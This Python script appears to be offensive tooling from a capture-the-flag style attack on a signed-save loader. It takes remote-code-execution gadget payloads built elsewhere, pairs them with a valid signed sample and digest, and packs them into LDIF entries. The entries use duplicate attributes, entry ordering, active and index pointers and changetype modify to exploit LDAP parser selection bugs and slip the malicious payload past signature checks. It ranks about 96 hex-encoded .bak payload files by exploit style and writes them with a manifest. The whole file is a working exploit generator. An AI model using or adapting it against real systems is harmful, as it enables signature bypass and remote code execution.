#!/usr/bin/env python3
"""Build a compact queue for LDIF/LDAP-entry inner parser differentials."""
from __future__ import annotations

import base64
import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-ldif-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def fold_ldif_line(line: bytes) -> bytes:
    if len(line) <= 74:
        return line
    chunks = [line[:74]]
    rest = line[74:]
    while rest:
        chunks.append(b" " + rest[:73])
        rest = rest[73:]
    return b"\n".join(chunks)


def attr(name: bytes, value: bytes, mode: str) -> bytes:
    if mode in {"b64attr", "b64folded"}:
        line = name + b":: " + base64.b64encode(value)
    else:
        line = name + b": " + value
    if mode in {"folded", "b64folded"}:
        return fold_ldif_line(line)
    return line


def entry(dn: bytes, lines: list[bytes]) -> bytes:
    return b"dn: " + dn + b"\n" + b"\n".join(lines) + b"\n\n"


def change_entry(dn: bytes, attr_name: bytes, value: bytes, mode: str) -> bytes:
    return entry(
        dn,
        [
            b"changetype: modify",
            b"replace: " + attr_name,
            attr(attr_name, value, mode),
            b"-",
        ],
    )


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    value_mode = str(rec.get("value_mode", ""))
    shape = str(rec.get("ldif_shape", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "index_zero" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if value_mode in {"b64attr", "b64folded"}:
        value += 20
    if value_mode in {"folded", "b64folded"}:
        value += 15
    if shape in {"active_entries", "indexed_entries", "changetype_modify"}:
        value += 10
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"value_mode:{rec.get('value_mode')}",
        f"ldif_shape:{rec.get('ldif_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    modes = ["plain", "b64attr", "folded", "b64folded"]
    rows: list[tuple[str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for fieldset, payload_key, digest_key in fieldsets:
        for mode in modes:
            valid_attrs = [attr(payload_key, valid_b64, mode), attr(digest_key, valid_digest, mode)]
            rce_attrs = [attr(payload_key, rce_b64, mode), attr(digest_key, valid_digest, mode)]
            rows.extend(
                [
                    (
                        "ldif_duplicate_attrs_valid_then_rce",
                        fieldset,
                        mode,
                        "duplicate_attrs",
                        entry(b"cn=save,dc=cucumber,dc=local", [*valid_attrs, *rce_attrs, attr(b"active", b"next", mode)]),
                    ),
                    (
                        "ldif_duplicate_attrs_rce_then_valid",
                        fieldset,
                        mode,
                        "duplicate_attrs",
                        entry(b"cn=save,dc=cucumber,dc=local", [*rce_attrs, *valid_attrs, attr(b"active", b"current", mode)]),
                    ),
                    (
                        "ldif_entries_valid_then_rce",
                        fieldset,
                        mode,
                        "entry_order",
                        entry(b"cn=current,dc=cucumber,dc=local", valid_attrs)
                        + entry(b"cn=next,dc=cucumber,dc=local", rce_attrs)
                        + entry(b"cn=active,dc=cucumber,dc=local", [attr(b"active", b"next", mode)]),
                    ),
                    (
                        "ldif_entries_rce_then_valid",
                        fieldset,
                        mode,
                        "entry_order",
                        entry(b"cn=next,dc=cucumber,dc=local", rce_attrs)
                        + entry(b"cn=current,dc=cucumber,dc=local", valid_attrs)
                        + entry(b"cn=active,dc=cucumber,dc=local", [attr(b"active", b"current", mode)]),
                    ),
                    (
                        "ldif_active_next",
                        fieldset,
                        mode,
                        "active_entries",
                        entry(b"cn=current,dc=cucumber,dc=local", [attr(b"name", b"current", mode), *valid_attrs])
                        + entry(b"cn=next,dc=cucumber,dc=local", [attr(b"name", b"next", mode), *rce_attrs])
                        + entry(b"cn=config,dc=cucumber,dc=local", [attr(b"active", b"next", mode)]),
                    ),
                    (
                        "ldif_active_current",
                        fieldset,
                        mode,
                        "active_entries",
                        entry(b"cn=next,dc=cucumber,dc=local", [attr(b"name", b"next", mode), *rce_attrs])
                        + entry(b"cn=current,dc=cucumber,dc=local", [attr(b"name", b"current", mode), *valid_attrs])
                        + entry(b"cn=config,dc=cucumber,dc=local", [attr(b"active", b"current", mode)]),
                    ),
                    (
                        "ldif_index_one",
                        fieldset,
                        mode,
                        "indexed_entries",
                        entry(b"cn=0,dc=cucumber,dc=local", [attr(b"index", b"0", mode), *valid_attrs])
                        + entry(b"cn=1,dc=cucumber,dc=local", [attr(b"index", b"1", mode), *rce_attrs])
                        + entry(b"cn=config,dc=cucumber,dc=local", [attr(b"activeIndex", b"1", mode)]),
                    ),
                    (
                        "ldif_index_zero",
                        fieldset,
                        mode,
                        "indexed_entries",
                        entry(b"cn=1,dc=cucumber,dc=local", [attr(b"index", b"1", mode), *rce_attrs])
                        + entry(b"cn=0,dc=cucumber,dc=local", [attr(b"index", b"0", mode), *valid_attrs])
                        + entry(b"cn=config,dc=cucumber,dc=local", [attr(b"activeIndex", b"0", mode)]),
                    ),
                    (
                        "ldif_changetype_modify_valid_then_rce",
                        fieldset,
                        mode,
                        "changetype_modify",
                        change_entry(b"cn=current,dc=cucumber,dc=local", payload_key, valid_b64, mode)
                        + change_entry(b"cn=current,dc=cucumber,dc=local", digest_key, valid_digest, mode)
                        + change_entry(b"cn=next,dc=cucumber,dc=local", payload_key, rce_b64, mode)
                        + change_entry(b"cn=next,dc=cucumber,dc=local", digest_key, valid_digest, mode)
                        + entry(b"cn=config,dc=cucumber,dc=local", [attr(b"active", b"next", mode)]),
                    ),
                    (
                        "ldif_changetype_modify_rce_then_valid",
                        fieldset,
                        mode,
                        "changetype_modify",
                        change_entry(b"cn=next,dc=cucumber,dc=local", payload_key, rce_b64, mode)
                        + change_entry(b"cn=next,dc=cucumber,dc=local", digest_key, valid_digest, mode)
                        + change_entry(b"cn=current,dc=cucumber,dc=local", payload_key, valid_b64, mode)
                        + change_entry(b"cn=current,dc=cucumber,dc=local", digest_key, valid_digest, mode)
                        + entry(b"cn=config,dc=cucumber,dc=local", [attr(b"active", b"current", mode)]),
                    ),
                ]
            )

    for mode in modes:
        valid_attr = attr(b"inner", valid_inner, mode)
        rce_attr = attr(b"inner", rce_inner, mode)
        rows.extend(
            [
                (
                    "ldif_full_inner_duplicate_valid_then_rce",
                    "inner",
                    mode,
                    "duplicate_attrs",
                    entry(b"cn=inner,dc=cucumber,dc=local", [valid_attr, rce_attr, attr(b"active", b"next", mode)]),
                ),
                (
                    "ldif_full_inner_duplicate_rce_then_valid",
                    "inner",
                    mode,
                    "duplicate_attrs",
                    entry(b"cn=inner,dc=cucumber,dc=local", [rce_attr, valid_attr, attr(b"active", b"current", mode)]),
                ),
                (
                    "ldif_full_inner_active_next",
                    "inner",
                    mode,
                    "active_entries",
                    entry(b"cn=current,dc=cucumber,dc=local", [valid_attr])
                    + entry(b"cn=next,dc=cucumber,dc=local", [rce_attr])
                    + entry(b"cn=config,dc=cucumber,dc=local", [attr(b"active", b"next", mode)]),
                ),
                (
                    "ldif_full_inner_active_current",
                    "inner",
                    mode,
                    "active_entries",
                    entry(b"cn=next,dc=cucumber,dc=local", [rce_attr])
                    + entry(b"cn=current,dc=cucumber,dc=local", [valid_attr])
                    + entry(b"cn=config,dc=cucumber,dc=local", [attr(b"active", b"current", mode)]),
                ),
                (
                    "ldif_full_inner_index_one",
                    "inner",
                    mode,
                    "indexed_entries",
                    entry(b"cn=0,dc=cucumber,dc=local", [attr(b"index", b"0", mode), valid_attr])
                    + entry(b"cn=1,dc=cucumber,dc=local", [attr(b"index", b"1", mode), rce_attr])
                    + entry(b"cn=config,dc=cucumber,dc=local", [attr(b"activeIndex", b"1", mode)]),
                ),
                (
                    "ldif_full_inner_index_zero",
                    "inner",
                    mode,
                    "indexed_entries",
                    entry(b"cn=1,dc=cucumber,dc=local", [attr(b"index", b"1", mode), rce_attr])
                    + entry(b"cn=0,dc=cucumber,dc=local", [attr(b"index", b"0", mode), valid_attr])
                    + entry(b"cn=config,dc=cucumber,dc=local", [attr(b"activeIndex", b"0", mode)]),
                ),
            ]
        )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, value_mode, ldif_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_ldif_{pattern_name}_{fieldset}_{value_mode}_{ldif_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_ldif",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "value_mode": value_mode,
                    "ldif_shape": ldif_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in LDIF entries to target LDAP parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_ldif_rank"] = idx
        rec["inner_ldif_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "value_modes": {}, "ldif_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("ldif_shapes", str(rec.get("ldif_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
